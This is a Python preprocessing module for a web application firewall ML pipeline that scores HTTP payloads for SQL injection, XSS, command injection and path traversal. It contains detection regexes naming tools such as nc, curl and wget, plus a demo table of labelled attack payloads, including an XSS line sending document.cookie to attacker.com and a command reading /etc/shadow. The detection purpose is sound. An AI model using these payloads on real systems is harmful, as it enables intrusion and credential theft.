"""
AEGIS AI — WAF Payload Inspection, SQLi & XSS Dataset Preprocessor Engine
Processes HTTP request payloads, URI query strings, and body parameters to detect injection attacks such as:
SQL Injection (`SELECT * FROM users WHERE id=' OR 1=1 --`), Cross-Site Scripting (XSS), Command Injection, and Path Traversal.

Performs lexical SQL/XSS keyword density analysis (`sqli_keyword_density`, `xss_keyword_density`), tautology/boolean
fuzzing detection (`tautology_flag`), comment syntax and statement termination detection (`comment_injection_flag`),
special character ratio & quote imbalance analysis (`special_char_ratio`, `quote_imbalance`), Shannon entropy analysis
(`payload_entropy`), formulation of the `injection_attack_risk_index`, mapping to the AEGIS 16-Dimensional Feature Vector
matrix (`vector_16d`), and stratified dataset splitting (`70% Train / 15% Validation / 15% Test`).
"""

import os
import re
import math
import logging
from pathlib import Path
from typing import Dict, List, Any, Optional, Union, Tuple

import numpy as np
import pandas as pd

from .base_preprocessor import DataCleaner, MissingValueHandler, DataNormalizer, DatasetSplitter

logger = logging.getLogger("aegis.ai.preprocessing.waf_payload")
if not logger.handlers:
    handler = logging.StreamHandler()
    formatter = logging.Formatter("[%(asctime)s] [%(levelname)s] [WAF-Payload] %(message)s")
    handler.setFormatter(formatter)
    logger.addHandler(handler)
    logger.setLevel(logging.INFO)


class WAFPayloadPreprocessor:
    """
    Dedicated Preprocessor for WAF HTTP Payload Inspection (SQLi, XSS, RCE, Path Traversal).
    Ingests schemas containing fields such as: [`Payload`, `Method`, `URI`, `Parameters`, `Headers`, `Label`].
    Folder Structure Target: /datasets/AEGIS_WAF_Payloads/ or /datasets/WAF/ (containing CSV/Parquet logs).
    """
    def __init__(self, raw_data_dir: Union[str, Path] = "/datasets/AEGIS_WAF_Payloads", output_dir: Union[str, Path] = "/datasets/processed/AEGIS_WAF_Payloads"):
        self.raw_data_dir = Path(raw_data_dir)
        self.output_dir = Path(output_dir)
        self.cleaner = DataCleaner(clip_outliers=True, quantile_lower=0.0005, quantile_upper=0.9995)
        self.missing_handler = MissingValueHandler(strategy="median", categorical_strategy="mode")
        self.normalizer = DataNormalizer(method="minmax", log_transform_cols=["payload_length"])
        self.splitter = DatasetSplitter(train_ratio=0.70, val_ratio=0.15, test_ratio=0.15)

        # Regex patterns for fast injection identification
        self.sqli_keywords = re.compile(r"\b(select|union|insert|update|delete|drop|alter|create|where|from|having|group\s+by|order\s+by|exec|execute|cast|convert|benchmark|sleep)\b", re.IGNORECASE)
        self.tautology_pattern = re.compile(r"(\b(or|and)\b\s*['\"]?(\w+|\d+)['\"]?\s*([=<>!]+)\s*['\"]?\3['\"]?|\b1\s*=\s*1\b|'a'\s*=\s*'a'|true\s*=\s*true)", re.IGNORECASE)
        self.sql_comments = re.compile(r"(--|#|/\*|\*/|;\s*\b(shutdown|drop|select|exec)\b)")
        self.xss_patterns = re.compile(r"(<script\b|javascript:|onerror\s*=|onload\s*=|alert\s*\(|prompt\s*\(|document\.cookie|<iframe\b)", re.IGNORECASE)
        self.cmd_injection_patterns = re.compile(r"(;\s*(cat|ls|whoami|id|uname|bash|sh|nc|curl|wget|powershell)\b|\|\s*(cat|ls|id)|`.*`|\$\(.*\))", re.IGNORECASE)
        self.path_traversal = re.compile(r"(\.\./|\.\.\\|%2e%2e%2f|%2e%2e/|\.\.%2f|/etc/passwd|c:\\windows)", re.IGNORECASE)

    def load_raw_dataset(self) -> pd.DataFrame:
        """Discovers and loads WAF payload records from /datasets/AEGIS_WAF_Payloads/."""
        if not self.raw_data_dir.exists():
            logger.warning(f"Raw directory '{self.raw_data_dir}' does not exist on disk yet.")
            return pd.DataFrame()

        files = list(self.raw_data_dir.glob("*.csv")) + list(self.raw_data_dir.glob("*.parquet")) + list(self.raw_data_dir.glob("*.json"))
        if not files:
            logger.warning(f"No CSV, Parquet, or JSON files found inside {self.raw_data_dir}")
            return pd.DataFrame()

        logger.info(f"Discovered {len(files)} WAF Payload files. Loading...")
        df_list = []
        for file_path in sorted(files):
            try:
                if file_path.suffix == ".csv":
                    df_chunk = pd.read_csv(file_path, low_memory=False, on_bad_lines="skip")
                elif file_path.suffix == ".parquet":
                    df_chunk = pd.read_parquet(file_path)
                elif file_path.suffix == ".json":
                    df_chunk = pd.read_json(file_path)
                else:
                    continue
                df_list.append(df_chunk)
                logger.debug(f"Loaded {file_path.name}: {len(df_chunk)} rows.")
            except Exception as e:
                logger.error(f"Failed reading {file_path}: {e}")

        if not df_list:
            return pd.DataFrame()

        full_df = pd.concat(df_list, ignore_index=True)
        logger.info(f"Concatenated raw WAF Payloads shape: {full_df.shape}")
        return full_df

    def calc_entropy(self, text: str) -> float:
        """Calculates Shannon entropy of a payload string to measure obfuscation and character distribution."""
        if not text or len(text) < 2:
            return 0.0
        prob = [float(text.count(c)) / len(text) for c in dict.fromkeys(list(text))]
        return -sum([p * math.log(p) / math.log(2.0) for p in prob if p > 0])

    def engineer_waf_payload_features(self, df: pd.DataFrame) -> pd.DataFrame:
        """
        Extracts lexical, syntax, tautology, quote balance, and entropy transformations from raw payload strings.
        Handles payloads like: `SELECT * FROM users WHERE id=' OR 1=1 --`.
        """
        logger.info("Extracting SQLi, XSS, RCE lexical and syntax vectors from WAF request payloads...")
        df_feat = df.copy()

        def get_payload_series() -> pd.Series:
            candidates = ["Payload", "payload", "query_string", "uri", "body", "request_string", "sql"]
            for c in candidates:
                if c in df_feat.columns:
                    return df_feat[c].astype(str).fillna("")
            # If no target column found, return empty strings
            return pd.Series("", index=df_feat.index)

        payloads = get_payload_series()
        df_feat["payload_clean"] = payloads

        # 1. Payload Length & Log Transformation
        df_feat["payload_length"] = payloads.apply(len).astype(float)
        df_feat["payload_length_log"] = np.log10(df_feat["payload_length"] + 1.0)

        # 2. SQLi Keyword Density (`SELECT`, `UNION`, `WHERE`, `FROM`, `OR`, `AND`, `DROP`)
        df_feat["sqli_keyword_count"] = payloads.apply(lambda p: len(self.sqli_keywords.findall(p))).astype(float)
        df_feat["sqli_keyword_density"] = np.clip(df_feat["sqli_keyword_count"] / 4.0, 0.0, 1.0)

        # 3. Boolean Tautology Flag (`OR 1=1`, `'a'='a'`, `OR true=true`)
        df_feat["tautology_flag"] = payloads.apply(lambda p: 1.0 if self.tautology_pattern.search(p) else 0.0)

        # 4. Comment Injection & Statement Termination Flag (`--`, `#`, `/*`, `;`)
        df_feat["comment_injection_flag"] = payloads.apply(lambda p: 1.0 if self.sql_comments.search(p) else 0.0)

        # 5. Quote Imbalance & Special Character Ratio
        def get_quote_imbalance(text: str) -> float:
            single_q = text.count("'")
            double_q = text.count('"')
            # An odd number of quotes indicates quote breaking / SQL escaping (`id=' OR 1=1 --`)
            return float((single_q % 2 != 0) or (double_q % 2 != 0))

        def get_special_char_ratio(text: str) -> float:
            if not text or len(text) == 0:
                return 0.0
            special_count = sum(1 for c in text if c in "=<'\">();|&#--+*%")
            return float(special_count) / float(len(text))

        df_feat["quote_imbalance"] = payloads.apply(get_quote_imbalance)
        df_feat["special_char_ratio"] = np.clip(payloads.apply(get_special_char_ratio) * 2.5, 0.0, 1.0)

        # 6. XSS & Command Injection Flags (`<script>`, `alert(`, `bash`, `| cat`)
        df_feat["xss_flag"] = payloads.apply(lambda p: 1.0 if self.xss_patterns.search(p) else 0.0)
        df_feat["cmd_injection_flag"] = payloads.apply(lambda p: 1.0 if self.cmd_injection_patterns.search(p) else 0.0)
        df_feat["path_traversal_flag"] = payloads.apply(lambda p: 1.0 if self.path_traversal.search(p) else 0.0)

        # 7. Shannon Entropy (`payload_entropy`)
        df_feat["payload_entropy"] = np.clip(payloads.apply(self.calc_entropy) / 6.0, 0.0, 1.0)

        # 8. Composite Injection Attack Risk Index
        df_feat["injection_attack_risk_index"] = np.clip(
            df_feat["tautology_flag"] * 0.30 +
            df_feat["comment_injection_flag"] * 0.25 +
            df_feat["sqli_keyword_density"] * 0.20 +
            df_feat["quote_imbalance"] * 0.15 +
            np.maximum(df_feat["xss_flag"], df_feat["cmd_injection_flag"]) * 0.30 +
            df_feat["path_traversal_flag"] * 0.25 +
            df_feat["special_char_ratio"] * 0.10,
            0.0, 1.0
        )

        return df_feat

    def engineer_aegis_16d_features(self, df: pd.DataFrame) -> pd.DataFrame:
        """
        Maps the WAF payload attributes into the standardized AEGIS 16-D Feature Vector:
        [cpu_utilization, memory_utilization, process_spawn_rate, socket_creation_rate,
         failed_login_velocity, file_entropy_score, network_bytes_in, network_bytes_out,
         dns_query_frequency, privilege_escalation, unsigned_binary_exec, registry_mutation_rate,
         failed_api_auth_rate, yara_match_severity, mitre_ttp_weight, offline_buffer_backlog]
        """
        logger.info("Synthesizing AEGIS 16-D Feature Vector matrix from WAF Payload attributes...")
        df_16d = pd.DataFrame(index=df.index)

        risk_idx = df.get("injection_attack_risk_index", pd.Series(0.0, index=df.index)).astype(float)
        sqli_dens = df.get("sqli_keyword_density", pd.Series(0.0, index=df.index)).astype(float)
        tautology = df.get("tautology_flag", pd.Series(0.0, index=df.index)).astype(float)
        comment = df.get("comment_injection_flag", pd.Series(0.0, index=df.index)).astype(float)
        quote_imb = df.get("quote_imbalance", pd.Series(0.0, index=df.index)).astype(float)
        entropy = df.get("payload_entropy", pd.Series(0.0, index=df.index)).astype(float)
        cmd_flag = df.get("cmd_injection_flag", pd.Series(0.0, index=df.index)).astype(float)
        xss_flag = df.get("xss_flag", pd.Series(0.0, index=df.index)).astype(float)

        # 0 & 1: cpu/memory utilization proxies based on payload string length density and SQL keyword complexity
        len_log = df.get("payload_length_log", pd.Series(0.0, index=df.index)).astype(float)
        df_16d["cpu_utilization"] = np.clip(len_log / 4.0, 0.0, 1.0)
        df_16d["memory_utilization"] = sqli_dens

        # 2 & 3: process spawn & socket creation proxies from command injection and path traversal
        df_16d["process_spawn_rate"] = cmd_flag
        df_16d["socket_creation_rate"] = df.get("path_traversal_flag", pd.Series(0.0, index=df.index)).astype(float)

        # 4 & 5: failed login velocity (here tautology flag / auth bypass attempt) & file entropy score (Shannon entropy)
        df_16d["failed_login_velocity"] = tautology
        df_16d["file_entropy_score"] = entropy

        # 6 & 7: network bytes in / out proxies from payload volume and quote/special char complexity
        df_16d["network_bytes_in"] = np.clip(len_log / 4.0, 0.0, 1.0)
        df_16d["network_bytes_out"] = df.get("special_char_ratio", pd.Series(0.0, index=df.index)).astype(float)

        # 8 & 9: dns query frequency & privilege escalation flag (tautology auth bypass OR comment truncation)
        df_16d["dns_query_frequency"] = xss_flag
        df_16d["privilege_escalation_flag"] = np.clip(tautology + comment, 0.0, 1.0)

        # 10 & 11: unsigned binary exec (command injection) & registry mutation rate (quote imbalance / syntax breaking)
        df_16d["unsigned_binary_exec"] = cmd_flag
        df_16d["registry_mutation_rate"] = quote_imb

        # 12 & 13: failed api auth rate & yara match severity proxies
        df_16d["failed_api_auth_rate"] = np.clip((tautology + sqli_dens) / 2.0, 0.0, 1.0)
        
        # Label handling
        if "label" in df.columns or "Label" in df.columns:
            label_s = df.get("Label", df.get("label", pd.Series("BENIGN_REQUEST", index=df.index))).astype(str).str.upper().str.strip()
            is_threat = ((label_s != "BENIGN") & (label_s != "BENIGN_REQUEST") & (label_s != "NORMAL") & (label_s != "0")).astype(float)
        else:
            # Heuristic classification for unlabeled WAF request payloads: high injection attack risk or exact SQLi pattern
            is_threat = ((risk_idx >= 0.50) | ((tautology == 1.0) & (comment == 1.0))).astype(float)
            label_s = is_threat.apply(lambda x: "SQL_INJECTION_ATTACK" if x == 1.0 else "BENIGN_REQUEST")

        df_16d["yara_match_severity"] = is_threat * 0.90
        df_16d["mitre_ttp_weight"] = is_threat * 0.95
        df_16d["offline_buffer_backlog"] = 0.0

        # Preserve class label
        df_16d["label"] = label_s.apply(lambda x: "BENIGN_REQUEST" if x in ["BENIGN", "NORMAL", "0"] else x)
        return df_16d

    def execute_pipeline(self, df_input: Optional[pd.DataFrame] = None) -> Dict[str, Any]:
        """Runs the complete WAF Payload cleaning, lexical/tautology extraction, normalization, and splitting."""
        logger.info("=== STARTING WAF PAYLOAD INSPECTION PREPROCESSING PIPELINE ===")
        df = df_input if df_input is not None else self.load_raw_dataset()
        if df.empty:
            # If no files exist on disk, create a demonstration dataframe containing the user's sample vector
            logger.info("No files found on disk in /datasets/AEGIS_WAF_Payloads. Initializing baseline demonstration table with standard web traffic and known injection vectors...")
            df = pd.DataFrame([
                {"Payload": "SELECT * FROM users WHERE id=' OR 1=1 --", "Method": "GET", "URI": "/login", "Label": "SQL_INJECTION_ATTACK"},
                {"Payload": "UNION SELECT password FROM users", "Method": "GET", "URI": "/account", "Label": "SQL_INJECTION_ATTACK"},
                {"Payload": "DROP TABLE users;", "Method": "POST", "URI": "/admin_exec", "Label": "SQL_INJECTION_ATTACK"},
                {"Payload": "' OR '1'='1' /*", "Method": "POST", "URI": "/authenticate", "Label": "SQL_INJECTION_ATTACK"},
                {"Payload": "UNION ALL SELECT null, username, password FROM admin_users#", "Method": "GET", "URI": "/products?id=1", "Label": "SQL_INJECTION_ATTACK"},
                {"Payload": "<script>document.location='http://attacker.com/steal?cookie='+document.cookie</script>", "Method": "POST", "URI": "/comments", "Label": "XSS_ATTACK"},
                {"Payload": "id=1024&category=electronics&sort=desc", "Method": "GET", "URI": "/items", "Label": "BENIGN_REQUEST"},
                {"Payload": "username=john.doe@company.com&session_token=a8f93k201lskd92", "Method": "POST", "URI": "/profile", "Label": "BENIGN_REQUEST"},
                {"Payload": "search_term=enterprise+cyber+security+platform&page=2", "Method": "GET", "URI": "/search", "Label": "BENIGN_REQUEST"},
                {"Payload": "1; DROP TABLE users; --", "Method": "POST", "URI": "/update_setting", "Label": "SQL_INJECTION_ATTACK"},
                {"Payload": "../../etc/passwd%00", "Method": "GET", "URI": "/download?file=doc.pdf", "Label": "PATH_TRAVERSAL"},
                {"Payload": "ping -c 4 127.0.0.1 && cat /etc/shadow", "Method": "POST", "URI": "/diagnostics", "Label": "COMMAND_INJECTION"}
            ])


        # Step 1: Clean column headers and drop duplicates
        df_clean = self.cleaner.clean_dataset(df)

        # Step 2: Extract domain features across the payload strings
        df_feat = self.engineer_waf_payload_features(df_clean)

        # Step 3: Identify numeric continuous columns
        num_cols = [c for c in df_feat.columns if c not in ["label", "payload_clean"] and pd.api.types.is_numeric_dtype(df_feat[c])]

        # Step 4: Missing value imputation
        df_imputed = self.missing_handler.fit_transform(df_feat, continuous_cols=num_cols, categorical_cols=["payload_clean"])

        # Step 5: Engineer AEGIS 16-D Feature Vector
        df_16d = self.engineer_aegis_16d_features(df_imputed)

        # Step 6: Normalize continuous features
        vec_cols = [c for c in df_16d.columns if c != "label"]
        df_normalized = self.normalizer.fit_transform(df_16d, continuous_cols=vec_cols)

        # Step 7: Stratified Split
        split_report = self.splitter.split_and_save(
            df=df_normalized, target_col="label", output_dir=self.output_dir, dataset_name="AEGIS_WAF_Payloads"
        )
        logger.info("=== WAF PAYLOAD INSPECTION PREPROCESSING PIPELINE COMPLETED SUCCESSFULLY ===")
        return split_report
